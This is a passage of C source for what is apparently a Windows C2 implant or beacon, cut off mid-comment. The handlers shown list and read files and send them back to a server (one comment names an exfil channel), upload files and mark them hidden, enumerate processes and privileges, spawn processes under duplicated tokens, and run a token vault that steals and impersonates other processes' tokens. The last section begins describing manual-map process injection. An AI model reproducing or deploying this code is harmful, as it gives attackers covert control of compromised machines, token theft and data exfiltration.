        e->name = name;
        ULARGE_INTEGER sz;
        sz.LowPart = fd.nFileSizeLow;
        sz.HighPart = fd.nFileSizeHigh;
        e->size = (long long)sz.QuadPart;
        filetime_to_string(&fd.ftLastWriteTime, e->modified, sizeof(e->modified));
        snprintf(e->attrs, sizeof(e->attrs), "%s",
                 attr_name(fd.dwFileAttributes));
        found++;
    } while (api.FindNextFileW(h, &fd));
    api.FindClose(h);

    qsort(entries, (size_t)found, sizeof(*entries), enum_entry_cmp);

    /* Hand-rolled JSON on a strbuf (c_json is gone from the implant). */
    strbuf sb;
    sb_init(&sb);
    int oom = 0;
    oom |= sb_lit(&sb, "{\"path\":");
    oom |= json_puts_sb(&sb, base.data ? base.data : "");
    xfree(wpattern);
    sb_free(&base);
    oom |= sb_lit(&sb, ",\"entries\":[");
    for (int i = 0; i < found; i++) {
        if (i > 0) {
            oom |= sb_lit(&sb, ",");
        }
        oom |= sb_lit(&sb, "{\"name\":");
        oom |= json_puts_sb(&sb, entries[i].name);
        oom |= sb_lit(&sb, ",\"is_dir\":");
        oom |= sb_appendf(&sb, "%d", entries[i].is_dir);
        oom |= sb_lit(&sb, ",\"size\":");
        oom |= sb_appendf(&sb, "%lld", entries[i].size);
        oom |= sb_lit(&sb, ",\"modified\":");
        oom |= json_puts_sb(&sb, entries[i].modified);
        oom |= sb_lit(&sb, ",\"attrs\":");
        oom |= json_puts_sb(&sb, entries[i].attrs);
        oom |= sb_lit(&sb, "}");
        xfree(entries[i].name);
    }
    xfree(entries);
    oom |= sb_lit(&sb, "]");
    if (truncated) {
        oom |= sb_lit(&sb, ",\"truncated\":true");
    }
    oom |= sb_lit(&sb, "}");
    if (oom) {
        sb_free(&sb);
        result_fail(out, "out of memory");
        return;
    }
    out->exit_code = 0;
    out->stdout_str = sb.data; /* caller frees */
}

static void do_type(const wire_task *task, size_t count, task_result *out)
{
    const char *path = wire_arg_path(task, count);
    if (!path || !*path) {
        result_fail(out, "missing 'path' argument");
        return;
    }
    char *resolved = resolve_session_path(path);
    size_t len = 0;
    char *content = read_whole_file(resolved, &len);
    xfree(resolved);
    if (!content) {
        result_fail(out, "cannot open '%s' (error %lu)", path,
                    (unsigned long)api.GetLastError());
        return;
    }
    if (len > IMPLANT_MAX_FILE) {
        len = IMPLANT_MAX_FILE;
        content[len] = '\0';
    }
    out->exit_code = 0;
    /* Raw-binary-safe: stdout serializes via strlen, so everything past
     * the first embedded NUL used to be LOST for binary files despite
     * the raw-passthrough expectation. NUL-free content keeps the console
     * passthrough; binary content rides as RES_DATA + a file name (the
     * BOF-exfil channel - the server stores result payloads). */
    if (!memchr(content, '\0', len)) {
        out->stdout_str = content;
        return;
    }
    out->data = content;
    out->data_len = len;
    char note[96];
    pic_snprintf(note, sizeof(note), "%lu bytes (binary payload)\n",
                 (unsigned long)len);
    out->stdout_str = xstrdup(note);
    /* Name the payload after the file's base name. */
    const char *base = path;
    for (const char *p = path; *p; p++) {
        if (*p == '\\' || *p == '/') {
            base = p + 1;
        }
    }
    if (*base) {
        out->file_name = xstrdup(base);
    }
}

static void do_download(const wire_task *task, size_t count, task_result *out)
{
    const char *path = wire_arg_path(task, count);
    if (!path || !*path) {
        result_fail(out, "missing 'path' argument");
        return;
    }
    char *resolved = resolve_session_path(path);
    size_t len = 0;
    char *content = read_whole_file(resolved, &len);
    xfree(resolved);
    if (!content) {
        result_fail(out, "cannot open '%s' (error %lu)", path,
                    (unsigned long)api.GetLastError());
        return;
    }
    if (len > IMPLANT_MAX_FILE) {
        len = IMPLANT_MAX_FILE;
    }
    out->exit_code = 0;
    out->data = content;       /* raw bytes, NUL-terminated */
    out->data_len = len;
}

static void do_upload(const wire_task *task, size_t count, task_result *out)
{
    const char *path = wire_arg_path(task, count);
    if (!path || !*path || task->data_len == 0) {
        result_fail(out, "missing 'path' argument");
        return;
    }
    int overwrite = task->flags & WIRE_UPLOAD_OVERWRITE ? 1 : 0;

    size_t dlen = task->data_len;
    if (dlen > IMPLANT_MAX_FILE) {
        result_fail(out, "payload exceeds %d bytes", IMPLANT_MAX_FILE);
        return;
    }
    char *resolved = resolve_session_path(path);
    int rc = write_whole_file(resolved, task->data, dlen, overwrite);
    if (rc == 0 && (task->flags & WIRE_UPLOAD_HIDDEN)) {
        /* Mark the fresh file hidden (keeping any other attributes the
         * writer left on it). Failure here is cosmetic - the file landed -
         * so it only colors the result text. */
        DWORD attrs = api.GetFileAttributesA(resolved);
        if (attrs == INVALID_FILE_ATTRIBUTES) {
            attrs = FILE_ATTRIBUTE_NORMAL;
        }
        api.SetFileAttributesA(resolved, attrs | FILE_ATTRIBUTE_HIDDEN);
    }
    xfree(resolved);
    if (rc == 0) {
        out->exit_code = 0;
        out->stdout_str = xstrdup("ok");
    } else if (rc == -2) {
        out->exit_code = 1;
        out->stderr_str = xstrdup("file exists (pass overwrite=true)");
    } else {
        result_fail(out, "write failed (error %lu)",
                    (unsigned long)api.GetLastError());
    }
}

/* ------------------------------------------------------------------ */
/* ps / privs                                                          */
/* ------------------------------------------------------------------ */

/* ------------------------------------------------------------------ */
/* ps row enrichment: running user / integrity / protection            */
/* ------------------------------------------------------------------ */

/*
 * Resolves a process token's user SID to "DOMAIN\account" (the bare
 * account name when no domain comes back). Degrades to "-" when the
 * token APIs are missing or the lookup fails. Exported via tasks.h:
 * token.c's vault listing reports it too.
 */
void token_user_name(HANDLE tok, char *out, size_t cap)
{
    if (!api.GetTokenInformation || !api.LookupAccountSidA) {
        snprintf(out, cap, "-");
        return;
    }
    DWORD len = 0;
    api.GetTokenInformation(tok, TokenUser, NULL, 0, &len);
    if (api.GetLastError() != ERROR_INSUFFICIENT_BUFFER || len == 0) {
        snprintf(out, cap, "-");
        return;
    }
    TOKEN_USER *tu = xmalloc(len);
    if (!tu) {
        snprintf(out, cap, "-");
        return;
    }
    char name[256] = "";
    char domain[256] = "";
    DWORD nameLen = sizeof(name);
    DWORD domainLen = sizeof(domain);
    SID_NAME_USE use;
    BOOL ok = api.GetTokenInformation(tok, TokenUser, tu, len, &len) &&
              api.LookupAccountSidA(NULL, tu->User.Sid, name, &nameLen, domain,
                                    &domainLen, &use);
    xfree(tu);
    if (!ok || name[0] == '\0') {
        snprintf(out, cap, "-");
        return;
    }
    if (domain[0] != '\0') {
        snprintf(out, cap, "%s\\%s", domain, name);
    } else {
        snprintf(out, cap, "%s", name);
    }
}

/*
 * Maps a token's mandatory integrity label (S-1-16-<rid>) to its
 * well-known name. Degrades to "-" when unavailable. Exported via
 * tasks.h: token.c's vault listing reports it too.
 */
void token_integrity_name(HANDLE tok, char *out, size_t cap)
{
    if (!api.GetTokenInformation || !api.GetSidSubAuthority ||
        !api.GetSidSubAuthorityCount) {
        snprintf(out, cap, "-");
        return;
    }
    DWORD len = 0;
    api.GetTokenInformation(tok, TokenIntegrityLevel, NULL, 0, &len);
    if (api.GetLastError() != ERROR_INSUFFICIENT_BUFFER || len == 0) {
        snprintf(out, cap, "-");
        return;
    }
    TOKEN_MANDATORY_LABEL *tml = xmalloc(len);
    if (!tml) {
        snprintf(out, cap, "-");
        return;
    }
    BOOL ok = api.GetTokenInformation(tok, TokenIntegrityLevel, tml, len, &len);
    const char *name = "?";
    if (ok) {
        PUCHAR count = api.GetSidSubAuthorityCount(tml->Label.Sid);
        if (count && *count > 0) {
            PDWORD rid =
                api.GetSidSubAuthority(tml->Label.Sid, (DWORD)(*count - 1));
            if (rid) {
                switch (*rid) {
                case SECURITY_MANDATORY_UNTRUSTED_RID:
                    name = "Untrusted";
                    break;
                case SECURITY_MANDATORY_LOW_RID:
                    name = "Low";
                    break;
                case SECURITY_MANDATORY_MEDIUM_RID:
                    name = "Medium";
                    break;
                case SECURITY_MANDATORY_MEDIUM_PLUS_RID:
                    name = "Medium+";
                    break;
                case SECURITY_MANDATORY_HIGH_RID:
                    name = "High";
                    break;
                case SECURITY_MANDATORY_SYSTEM_RID:
                    name = "System";
                    break;
                case SECURITY_MANDATORY_PROTECTED_PROCESS_RID:
                    name = "Protected";
                    break;
                default:
                    break;
                }
            }
        }
    }
    xfree(tml);
    snprintf(out, cap, "%s", name);
}

/*
 * AppContainer detection (the Processes tab's CONTAINER column). A
 * sandboxed process (UWP / Store app, sandboxed browser tab) carries
 * dynamically allocated S-1-16-* SIDs in its token's GROUP list: its
 * container SID plus one SID per granted capability. Those live in the
 * same "mandatory label" authority (S-1-16) as the well-known integrity
 * levels but ABOVE them; a non-containerized process has none, so
 * "some S-1-16 group SID that is not a well-known label" means
 * containerized. Value-range heuristic — the allocator's pool start is
 * not documented — but every well-known label RID is enumerated
 * explicitly, so false positives would need the allocator to hand out
 * a RID below the labels.
 *
 * The container SID is allocated when the container is created, before
 * its capabilities, so the LOWEST sandbox SID found is most likely the
 * container itself; it is reported for correlation with other tools
 * (the value is host-local — dynamically allocated per machine).
 * Degrades to "-" when the token cannot be read.
 */
static void token_container_name(HANDLE tok, char *out, size_t cap)
{
    snprintf(out, cap, "-");
    if (!api.GetTokenInformation || !api.GetSidSubAuthority ||
        !api.GetSidSubAuthorityCount) {
        return;
    }
    DWORD len = 0;
    api.GetTokenInformation(tok, TokenGroups, NULL, 0, &len);
    if (api.GetLastError() != ERROR_INSUFFICIENT_BUFFER || len == 0) {
        return;
    }
    TOKEN_GROUPS *groups = xmalloc(len);
    if (!groups) {
        return;
    }
    if (!api.GetTokenInformation(tok, TokenGroups, groups, len, &len)) {
        xfree(groups);
        return;
    }
    int found = 0;
    DWORD lowest = 0;
    for (DWORD i = 0; i < groups->GroupCount; i++) {
        const PSID sid = groups->Groups[i].Sid;
        if (!sid) {
            continue;
        }
        /* SID layout: byte 0 = revision, bytes 1-6 = identifier
         * authority (big-endian), byte 7 = sub-authority count. Only
         * S-1-16 (mandatory label) SIDs with a single sub-authority
         * (the RID) can be integrity labels or sandbox SIDs. */
        const BYTE *raw = (const BYTE *)sid;
        if (raw[0] != 1 || raw[1] || raw[2] || raw[3] || raw[4] ||
            raw[5] || raw[6] != 16) {
            continue;
        }
        PUCHAR count = api.GetSidSubAuthorityCount(sid);
        if (!count || *count != 1) {
            continue;
        }
        PDWORD rid = api.GetSidSubAuthority(sid, 0);
        if (!rid) {
            continue;
        }
        /* Well-known integrity labels are not sandbox SIDs. */
        switch (*rid) {
        case SECURITY_MANDATORY_UNTRUSTED_RID:
        case SECURITY_MANDATORY_LOW_RID:
        case SECURITY_MANDATORY_MEDIUM_RID:
        case SECURITY_MANDATORY_MEDIUM_PLUS_RID:
        case SECURITY_MANDATORY_HIGH_RID:
        case SECURITY_MANDATORY_SYSTEM_RID:
        case SECURITY_MANDATORY_PROTECTED_PROCESS_RID:
            continue;
        }
        found = 1;
        if (!lowest || *rid < lowest) {
            lowest = *rid;
        }
    }
    xfree(groups);
    if (found) {
        snprintf(out, cap, "AppContainer (S-1-16-%lu)",
                 (unsigned long)lowest);
    }
}

/*
 * Maps a process's protection level to a display name. PS_PROTECTION is
 * a single byte — Type (bits 0-2: 0 none / 1 light / 2 full), Audit
 * (bit 3), Signer (bits 4-7) — read via the native
 * NtQueryInformationProcess(ProcessProtectionInformation = 61). Degrades
 * to "-" when the API is missing or the query fails.
 */
static void process_protection_name(HANDLE hProc, char *out, size_t cap)
{
    if (!api.NtQueryInformationProcess) {
        snprintf(out, cap, "-");
        return;
    }
    UCHAR prot = 0;
    LONG st = api.NtQueryInformationProcess(hProc, 61, &prot, sizeof(prot),
                                            NULL);
    if (st < 0) {
        snprintf(out, cap, "-");
        return;
    }
    const DWORD type = prot & 0x7;
    const DWORD signer = (prot >> 4) & 0xF;
    const char *name;
    if (type == 0) {
        name = "-"; /* not protected */
    } else if (type == 1) {
        /* Protected light (PPL): label by signer. */
        switch (signer) {
        case 3: name = "antimalware-light"; break; /* Antimalware (Defender) */
        case 6: name = "winTcb";             break; /* WinTcb */
        case 4: name = "lsa";                break; /* Lsa (lsass) */
        case 5: name = "windows";            break; /* Windows */
        case 7: name = "winsystem";          break; /* WinSystem */
        case 8: name = "app";                break; /* Store app */
        default: name = "ppl";               break; /* generic PPL */
        }
    } else {
        name = "protected"; /* type == 2: fully protected */
    }
    snprintf(out, cap, "%s", name);
}

/*
 * Process bitness. The implant is built x64, so IsWow64Process() is
 * authoritative for the target: a WOW64 target is a 32-bit (x86) process
 * running on 64-bit Windows, a non-WOW64 target is 64-bit (x64). Degrades
 * to "-" when the API is missing or the query fails.
 */
static void process_bits_name(HANDLE hProc, char *out, size_t cap)
{
    if (!api.IsWow64Process) {
        snprintf(out, cap, "-");
        return;
    }
    BOOL wow64 = FALSE;
    if (!api.IsWow64Process(hProc, &wow64)) {
        snprintf(out, cap, "-");
        return;
    }
    snprintf(out, cap, "%s", wow64 ? "x86" : "x64");
}

static void do_ps(const wire_task *task, size_t count, task_result *out)
{
    (void)task;
    (void)count;
    strbuf sb;
    sb_init(&sb);
    /* Tab-separated: USER and NAME can both contain spaces, so a space
     * (token) delimiter would be ambiguous. The client splits on '\t'. */
    sb_appendf(&sb,
               "PID\tPPID\tSESS\tUSER\tINTEGRITY\tCONTAINER\tPROTECTION\t"
               "BITS\tNAME\n");

    HANDLE snap = api.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        result_fail(out, "CreateToolhelp32Snapshot failed (error %lu)",
                    (unsigned long)api.GetLastError());
        sb_free(&sb);
        return;
    }
    /* W enumeration: the A variant garbles non-ASCII process names
     * through the ANSI codepage; names are converted to UTF-8 for the
     * wire (the client splits rows on '\t'). */
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (api.Process32FirstW(snap, &pe)) {
        do {
            DWORD sess = 0;
            api.ProcessIdToSessionId(pe.th32ProcessID, &sess);
            /* Enrich the row with the process's user / integrity /
             * container / protection / bitness. Each degrades to "-"
             * when the query fails (a process we cannot open, or an API
             * the host lacks). */
            char user[520] = "-"; /* domain\account: 2 x 256 + '\\' + NUL */
            char integrity[24] = "-";
            char container[48] = "-";
            char protection[24] = "-";
            char bits[8] = "-";
            HANDLE hProc = api.OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION,
                                           FALSE, pe.th32ProcessID);
            if (hProc) {
                HANDLE hTok = NULL;
                if (api.OpenProcessToken(hProc, TOKEN_QUERY, &hTok)) {
                    token_user_name(hTok, user, sizeof(user));
                    token_integrity_name(hTok, integrity, sizeof(integrity));
                    token_container_name(hTok, container, sizeof(container));
                    api.CloseHandle(hTok);
                }
                process_protection_name(hProc, protection, sizeof(protection));
                process_bits_name(hProc, bits, sizeof(bits));
                api.CloseHandle(hProc);
            }
            char *name = wide_to_utf8(pe.szExeFile);
            sb_appendf(&sb, "%lu\t%lu\t%lu\t%s\t%s\t%s\t%s\t%s\t%s\n",
                       (unsigned long)pe.th32ProcessID,
                       (unsigned long)pe.th32ParentProcessID,
                       (unsigned long)sess, user, integrity, container,
                       protection, bits, name ? name : "?");
            xfree(name);
        } while (api.Process32NextW(snap, &pe));
    } else {
        sb_appendf(&sb, "(snapshot empty: error %lu)",
                   (unsigned long)api.GetLastError());
    }
    api.CloseHandle(snap);

    out->exit_code = 0;
    out->stdout_str = sb.data ? sb.data : xstrdup("");
}

/* Friendly descriptions for the well-known privileges; anything else in a
 * token shows as "(other)". */
static const char *priv_description(const char *name)
{
    static const struct {
        const char *name;
        const char *desc;
    } table[] = {
        {"SeAssignPrimaryTokenPrivilege", "replace a process's token"},
        {"SeIncreaseQuotaPrivilege", "adjust memory quotas"},
        {"SeTcbPrivilege", "act as part of the OS"},
        {"SeCreateTokenPrivilege", "create a token object"},
        {"SeLockMemoryPrivilege", "lock pages in memory"},
        {"SeIncreaseBasePriorityPrivilege", "increase scheduling priority"},
        {"SeLoadDriverPrivilege", "load and unload device drivers"},
        {"SeSystemProfilePrivilege", "profile system performance"},
        {"SeSystemtimePrivilege", "change the system time"},
        {"SeProfileSingleProcessPrivilege", "profile a single process"},
        {"SeIncreaseWorkingSetPrivilege", "increase a process working set"},
        {"SeCreatePagefilePrivilege", "create a pagefile"},
        {"SeBackupPrivilege", "back up files and directories"},
        {"SeRestorePrivilege", "restore files and directories"},
        {"SeShutdownPrivilege", "shut down the system"},
        {"SeDebugPrivilege", "debug programs"},
        {"SeSystemEnvironmentPrivilege", "modify firmware environment values"},
        {"SeManageVolumePrivilege", "perform volume operations"},
        {"SeTakeOwnershipPrivilege", "take ownership of files"},
        {"SeSecurityPrivilege", "manage auditing and the security log"},
        {"SeRelabelPrivilege", "modify an object's arbitrary access control"},
        {"SeTrustedCredManAccessPrivilege", "access Credential Manager"},
        {"SeImpersonatePrivilege", "impersonate a client after authentication"},
        {"SeEnableDelegationPrivilege", "trust computer accounts for delegation"},
        {"SeRemoteShutdownPrivilege", "force shutdown from a remote system"},
        {"SeMachineAccountPrivilege", "add workstations to a domain"},
        {"SeCreateGlobalPrivilege", "create symbolic links / global objects"},
    };
    for (size_t i = 0; i < sizeof(table) / sizeof(table[0]); i++) {
        if (table[i].desc && strcmp(table[i].name, name) == 0) {
            return table[i].desc;
        }
    }
    return "(other)";
}

static void do_privs(const wire_task *task, size_t count, task_result *out)
{
    (void)task;
    (void)count;
    /* advapi32 slots stay NULL when the host's advapi32 lacks them -
     * degrade to a failed result instead of calling through NULL. */
    if (!api.OpenProcessToken || !api.GetTokenInformation ||
        !api.LookupPrivilegeNameA) {
        result_fail(out, "advapi32 token APIs unavailable");
        return;
    }
    HANDLE tok = NULL;
    if (!api.OpenProcessToken(api.GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        result_fail(out, "OpenProcessToken failed (error %lu)",
                    (unsigned long)api.GetLastError());
        return;
    }

    DWORD len = 0;
    api.GetTokenInformation(tok, TokenPrivileges, NULL, 0, &len);
    if (api.GetLastError() != ERROR_INSUFFICIENT_BUFFER || len == 0) {
        api.CloseHandle(tok);
        result_fail(out, "api.GetTokenInformation(size) failed (error %lu)",
                    (unsigned long)api.GetLastError());
        return;
    }
    TOKEN_PRIVILEGES *tp = xmalloc(len);
    if (!tp) {
        api.CloseHandle(tok);
        result_fail(out, "out of memory");
        return;
    }
    if (!api.GetTokenInformation(tok, TokenPrivileges, tp, len, &len)) {
        DWORD err = api.GetLastError();
        xfree(tp);
        api.CloseHandle(tok);
        result_fail(out, "GetTokenInformation failed (error %lu)",
                    (unsigned long)err);
        return;
    }
    api.CloseHandle(tok);

    strbuf sb;
    sb_init(&sb);
    sb_appendf(&sb, "%-42s %-9s %s\n", "Privilege", "State", "Description");
    for (DWORD i = 0; i < tp->PrivilegeCount; i++) {
        char name[128] = "?";
        DWORD nlen = sizeof(name);
        if (!api.LookupPrivilegeNameA(NULL, &tp->Privileges[i].Luid, name, &nlen) ||
            nlen == 0) {
            strcpy(name, "(unknown)");
        }
        int enabled = (tp->Privileges[i].Attributes & SE_PRIVILEGE_ENABLED) != 0;
        sb_appendf(&sb, "%-42s %-9s %s\n", name,
                   enabled ? "enabled" : "disabled", priv_description(name));
    }
    xfree(tp);

    out->exit_code = 0;
    out->stdout_str = sb.data ? sb.data : xstrdup("");
}

/* ------------------------------------------------------------------ */
/* spawn / spawnas - run a child under a duplicated primary token      */
/* ------------------------------------------------------------------ */

/*
 * Builds a command line from {path, args}, duplicates a primary token (the
 * implant's own for `spawn`, the target process's for `spawnas`) and creates
 * the child with it as CreateProcessAsUserA's hToken. Reports the new PID on
 * stdout.
 */
static void spawn_process(const wire_task *task, size_t count, DWORD target_pid,
                          task_result *out)
{
    /* Token-duplication path needs the advapi32 slots; they are NULL on
     * hosts whose advapi32 lacks them. */
    if (!api.OpenProcessToken || !api.DuplicateTokenEx ||
        !api.CreateProcessAsUserA) {
        result_fail(out, "advapi32 token APIs unavailable");
        return;
    }
    const char *path = wire_arg_path(task, count);
    if (!path || !*path) {
        /* spawnas without a path falls back to a shell, like CS. */
        path = target_pid ? "cmd.exe" : NULL;
        if (!path) {
            result_fail(out, "missing 'path' argument");
            return;
        }
    }

    strbuf cmdline;
    sb_init(&cmdline);
    append_quoted_arg(&cmdline, path);
    const wire_str *args_list = wire_args_list(task, count);
    for (size_t ai = 0; ai < count; ai++)
        append_quoted_arg(&cmdline, args_list[ai].data ? args_list[ai].data : "");

    HANDLE src = NULL;
    if (target_pid) {
        HANDLE hproc =
            api.OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, target_pid);
        if (!hproc) {
            sb_free(&cmdline);
            result_fail(out, "api.OpenProcess(%lu) failed (error %lu)",
                        (unsigned long)target_pid,
                        (unsigned long)api.GetLastError());
            return;
        }
        if (!api.OpenProcessToken(hproc, TOKEN_QUERY | TOKEN_DUPLICATE, &src)) {
            DWORD err = api.GetLastError();
            api.CloseHandle(hproc);
            sb_free(&cmdline);
            result_fail(out, "api.OpenProcessToken(%lu) failed (error %lu)",
                        (unsigned long)target_pid, (unsigned long)err);
            return;
        }
        api.CloseHandle(hproc);
    } else if (!api.OpenProcessToken(api.GetCurrentProcess(), TOKEN_QUERY | TOKEN_DUPLICATE,
                                 &src)) {
        sb_free(&cmdline);
        result_fail(out, "OpenProcessToken failed (error %lu)",
                    (unsigned long)api.GetLastError());
        return;
    }

    HANDLE primary = NULL;
    if (!api.DuplicateTokenEx(src, TOKEN_ALL_ACCESS, NULL, SecurityIdentification,
                          TokenPrimary, &primary)) {
        DWORD err = api.GetLastError();
        api.CloseHandle(src);
        sb_free(&cmdline);
        result_fail(out, "DuplicateTokenEx failed (error %lu)",
                    (unsigned long)err);
        return;
    }
    api.CloseHandle(src);

    PROCESS_INFORMATION pi;
    memset(&pi, 0, sizeof(pi));
    STARTUPINFOA si;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);

    /* Ship the duplicated PRIMARY token explicitly as hToken: the child
     * gets exactly that identity. (The earlier SetThreadToken-then-NULL-
     * token dance fed a primary token to SetThreadToken, which demands an
     * impersonation token — it failed with ERROR_BAD_TOKEN_TYPE 1349 —
     * and the thread-token route was ambiguous anyway.) The thread's own
     * token — including any vault impersonation — is untouched, so no
     * re-apply is needed. */
    BOOL ok = api.CreateProcessAsUserA(primary, NULL, cmdline.data, NULL, NULL,
                                   FALSE, 0, NULL, NULL, &si, &pi);
    api.CloseHandle(primary);
    sb_free(&cmdline);

    if (!ok) {
        result_fail(out, "CreateProcessAsUser failed (error %lu)",
                    (unsigned long)api.GetLastError());
        return;
    }
    char msg[64];
    snprintf(msg, sizeof(msg), "spawned PID %lu",
              (unsigned long)pi.dwProcessId);
    msg[sizeof(msg) - 1] = '\0';
    out->exit_code = 0;
    out->stdout_str = xstrdup(msg);
    api.CloseHandle(pi.hProcess);
    api.CloseHandle(pi.hThread);
}

/* ------------------------------------------------------------------ */
/* token vault                                                          */
/* ------------------------------------------------------------------ */

/*
 * do_token: the token vault task (implant/src/token.c). The subcommand
 * rides TK_PATH (the keylog precedent), the slot/pid REUSES TK_PID
 * (1-based slots — 0 means absent, the pid convention) and an optional
 * steal label the first TK_ARG slot:
 *   steal [pid] [label]   duplicate a process token into the vault
 *   impersonate <slot>    put a vaulted token on this thread
 *   restore               revert to the implant's own token (rev2self)
 *   list                  show the vault
 */
static void do_token(const wire_task *task, size_t count, task_result *out)
{
    const char *action = task->path.data;
    if (!action || !*action) {
        result_fail(out,
                    "token requires an 'action' argument "
                    "(steal|impersonate|restore|list)");
        return;
    }
    const wire_str *args_list = wire_args_list(task, count);

    if (strcmp(action, "steal") == 0) {
        const char *label =
            (count && args_list[0].data) ? args_list[0].data : "";
        int slot = 0;
        DWORD err = 0;
        int rc = token_vault_steal(task->pid, label, &slot, &err);
        if (rc == -2) {
            result_fail(out, "token vault full (%d slots)", TOKEN_VAULT_SLOTS);
            return;
        }
        if (rc != 0) {
            result_fail(out, "token steal failed (error %lu)",
                        (unsigned long)err);
            return;
        }
        HANDLE tok = token_vault_slot_token((uint32_t)slot);
        char user[256] = "-";
        char integrity[24] = "-";
        token_user_name(tok, user, sizeof(user));
        token_integrity_name(tok, integrity, sizeof(integrity));
        out->exit_code = 0;
        char msg[512];
        int n = task->pid
                    ? pic_snprintf(msg, sizeof(msg),
                                   "stolen %s (%s) from pid %lu -> slot %d",
                                   user, integrity, (unsigned long)task->pid,
                                   slot)
                    : pic_snprintf(msg, sizeof(msg),
                                   "stolen %s (%s) from the implant -> slot %d",
                                   user, integrity, slot);
        if (n >= 0 && label[0] && (size_t)n < sizeof(msg)) {
            pic_snprintf(msg + n, sizeof(msg) - (size_t)n, " \"%s\"", label);
        }
        out->stdout_str = xstrdup(msg);
        return;
    }

    if (strcmp(action, "impersonate") == 0) {
        if (!task->pid || task->pid > TOKEN_VAULT_SLOTS) {
            result_fail(out, "token impersonate requires a slot (1-%d; "
                             "token list shows them)",
                        TOKEN_VAULT_SLOTS);
            return;
        }
        DWORD err = 0;
        int rc = token_vault_impersonate(task->pid, &err);
        if (rc == -1) {
            result_fail(out, "unknown vault slot %lu (token list shows them)",
                        (unsigned long)task->pid);
            return;
        }
        if (rc != 0) {
            result_fail(out, "SetThreadToken failed (error %lu)",
                        (unsigned long)err);
            return;
        }
        HANDLE tok = token_vault_slot_token(task->pid);
        char user[256] = "-";
        char integrity[24] = "-";
        token_user_name(tok, user, sizeof(user));
        token_integrity_name(tok, integrity, sizeof(integrity));
        out->exit_code = 0;
        char msg[320];
        pic_snprintf(msg, sizeof(msg), "impersonating slot %lu: %s (%s)",
                     (unsigned long)task->pid, user, integrity);
        out->stdout_str = xstrdup(msg);
        return;
    }

    if (strcmp(action, "restore") == 0) {
        int was_active = 0;
        if (token_vault_restore(&was_active) != 0) {
            result_fail(out, "SetThreadToken(NULL, NULL) failed");
            return;
        }
        out->exit_code = 0;
        out->stdout_str = xstrdup(was_active
                                      ? "reverted to the implant's own token"
                                      : "not impersonating (nothing to revert)");
        return;
    }

    if (strcmp(action, "list") == 0) {
        strbuf sb;
        sb_init(&sb);
        token_vault_list(&sb);
        out->exit_code = 0;
        out->stdout_str = sb.data ? sb.data : xstrdup("");
        return;
    }

    result_fail(out,
                "unknown token action '%s' (steal|impersonate|restore|list)",
                action);
}

/* ------------------------------------------------------------------ */
/* killproc - force-terminate a process by pid (pure WinAPI)           */
/* ------------------------------------------------------------------ */

/*
 * do_killproc: OpenProcess(PROCESS_TERMINATE) + TerminateProcess. No
 * shell/taskkill detour — the pid rides in the task's TK_PID field and the
 * target is force-terminated directly through the resolved API table.
 */
static void do_killproc(const wire_task *task, task_result *out)
{
    if (!task->pid) {
        result_fail(out, "missing 'pid' argument");
        return;
    }
    HANDLE hproc = api.OpenProcess(PROCESS_TERMINATE, FALSE, (DWORD)task->pid);
    if (!hproc) {
        result_fail(out, "OpenProcess(%lu) failed (error %lu)",
                    (unsigned long)task->pid,
                    (unsigned long)api.GetLastError());
        return;
    }
    BOOL ok = api.TerminateProcess(hproc, 0);
    DWORD err = ok ? 0 : api.GetLastError();
    api.CloseHandle(hproc);
    if (!ok) {
        result_fail(out, "TerminateProcess(%lu) failed (error %lu)",
                    (unsigned long)task->pid, (unsigned long)err);
        return;
    }
    char msg[64];
    snprintf(msg, sizeof(msg), "killed PID %lu", (unsigned long)task->pid);
    msg[sizeof(msg) - 1] = '\0';
    out->exit_code = 0;
    out->stdout_str = xstrdup(msg);
}

/* ------------------------------------------------------------------ */

/*
 * do_del: delete a file or an empty directory (Files-tab right-click
 * "Delete"). Files go through DeleteFileA; hidden/read-only targets get
 * their attributes cleared first so the delete can succeed (the operator
 * opted in explicitly, so clobbering the flag is expected). If the path
 * is a directory DeleteFileA fails with ERROR_ACCESS_DENIED, so fall back
 * to RemoveDirectoryA — which only removes EMPTY directories, giving the
 * operator an honest error message otherwise.
 */
static void do_del(const wire_task *task, size_t count, task_result *out)
{
    const char *path = wire_arg_path(task, count);
    if (!path || !*path) {
        result_fail(out, "missing 'path' argument");
        return;
    }
    char *resolved = resolve_session_path(path);
    if (!resolved) {
        result_fail(out, "cannot resolve '%s'", path);
        return;
    }
    /* Clear hidden/read-only first; a FAILED delete restores them (the
     * file should not be left attribute-mutated just because the delete
     * did not land). */
    DWORD attrs = api.GetFileAttributesA(resolved);
    int cleared = 0;
    if (attrs != INVALID_FILE_ATTRIBUTES &&
        (attrs & (FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_READONLY))) {
        if (api.SetFileAttributesA(resolved,
                                   attrs & ~(FILE_ATTRIBUTE_HIDDEN |
                                             FILE_ATTRIBUTE_READONLY))) {
            cleared = 1;
        }
    }
    BOOL ok = api.DeleteFileA(resolved);
    DWORD err = ok ? 0 : api.GetLastError();
    if (!ok && err == ERROR_ACCESS_DENIED) {
        /* Likely a directory: try the directory-only path. */
        ok = api.RemoveDirectoryA(resolved);
        err = ok ? 0 : api.GetLastError();
    }
    if (!ok && cleared) {
        api.SetFileAttributesA(resolved, attrs); /* roll back */
    }
    if (!ok) {
        char msg[256];
        snprintf(msg, sizeof(msg), "failed to delete '%s' (error %lu)",
                 resolved, (unsigned long)err);
        msg[sizeof(msg) - 1] = '\0';
        xfree(resolved);
        result_fail(out, "%s", msg);
        return;
    }
    xfree(resolved);
    out->exit_code = 0;
    out->stdout_str = xstrdup("deleted");
}

/* ------------------------------------------------------------------ */
/* inject - manual-map a PIC blob into a target process                */
/* ------------------------------------------------------------------ */

/*
 * do_inject: manual-mapping injection of a 'bin' PIC blob, four methods
 * (the <method> argument; the server pins the same list in INJECT_METHODS):
 *
 *   createremotethread - map the blob, CreateRemoteThread(base + entry).
 *                        The textbook technique; pic_main spawns the beacon
 *                        on its OWN thread and returns, so waiting on that
 *                        thread is the success signal.
 *   apc                - map the blob, QueueUserAPC(entry) on the target's
 *                        first openable thread. No new thread; the entry
 *                        runs whenever that thread next enters an
